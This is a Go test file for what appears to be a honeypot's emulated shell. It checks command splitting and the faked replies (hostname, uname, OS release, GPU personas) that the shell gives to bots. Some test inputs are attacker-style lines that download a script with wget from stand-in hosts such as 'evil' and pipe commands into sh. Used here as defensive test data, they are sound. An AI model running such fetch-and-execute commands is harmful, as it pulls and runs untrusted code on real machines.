package shell

import (
	"strings"
	"testing"
)

func TestSplitBySemicolonOutsideQuotes(t *testing.T) {
	got := SplitBySemicolonOutsideQuotes("a; b 'x;y'; \"z;w\"")
	if len(got) != 3 || got[0] != "a" || got[1] != " b 'x;y'" || got[2] != ` "z;w"` {
		t.Fatalf("unexpected split: %#v", got)
	}
}

func TestSplitCommandLine(t *testing.T) {
	got := SplitCommandLine(`cd /tmp && wget http://a.com/x; echo "a|b" | sh || true`)
	want := []string{"cd /tmp ", " wget http://a.com/x", ` echo "a|b" `, " sh ", " true"}
	if len(got) != len(want) {
		t.Fatalf("got %#v, want %#v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("part %d = %q, want %q", i, got[i], want[i])
		}
	}
}

func TestEmulateCommand(t *testing.T) {
	p := personas[0]
	cases := []struct {
		line, user, want string
	}{
		{"whoami", "bot", "bot\n"},
		{"uname -m", "bot", "x86_64\n"},
		{"uname", "bot", "Linux\n"},
		{"hostname", "bot", "box\n"},
		{"cat /etc/hostname", "bot", "box\n"},
		{"echo ARCH:; cat /dev/null > /tmp/x", "bot", "ARCH:x86_64\n"},
		{"cd /tmp; pwd", "bot", "/home/bot\n"},
		{"nproc", "bot", "4\n"},
		{"unknowncmd", "bot", "bash: unknowncmd: command not found\n"},
	}
	for _, tc := range cases {
		if got := EmulateCommand(tc.line, tc.user, "box", p); got != tc.want {
			t.Errorf("EmulateCommand(%q) = %q, want %q", tc.line, got, tc.want)
		}
	}

	if got := EmulateCommand("uname -a", "bot", "box", p); !strings.Contains(got, "box") || !strings.Contains(got, p.KernelRelease) {
		t.Errorf("uname -a = %q", got)
	}
	if got := EmulateCommand("cat /etc/os-release", "bot", "box", p); !strings.Contains(got, `PRETTY_NAME="Debian GNU/Linux 12`) {
		t.Errorf("os-release = %q", got)
	}
	if got := EmulateCommand("systemd-detect-virt", "bot", "box", p); got != "kvm\n" {
		t.Errorf("virt = %q", got)
	}
	if got := EmulateCommand("wget http://evil/a.sh", "bot", "box", p); got == "" {
		t.Error("wget produced no output")
	}
	if got := EmulateCommand("echo hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("echo = %q", got)
	}
	nvidia := personas[3]
	if got := EmulateCommand("nvidia-smi -q | grep 'Product Name'", "bot", "box", nvidia); !strings.Contains(got, "GTX 1080") {
		t.Errorf("nvidia = %q", got)
	}
	if got := EmulateCommand("nvidia-smi", "bot", "box", p); !strings.Contains(got, "command not found") {
		t.Errorf("nvidia-smi on intel = %q", got)
	}
}
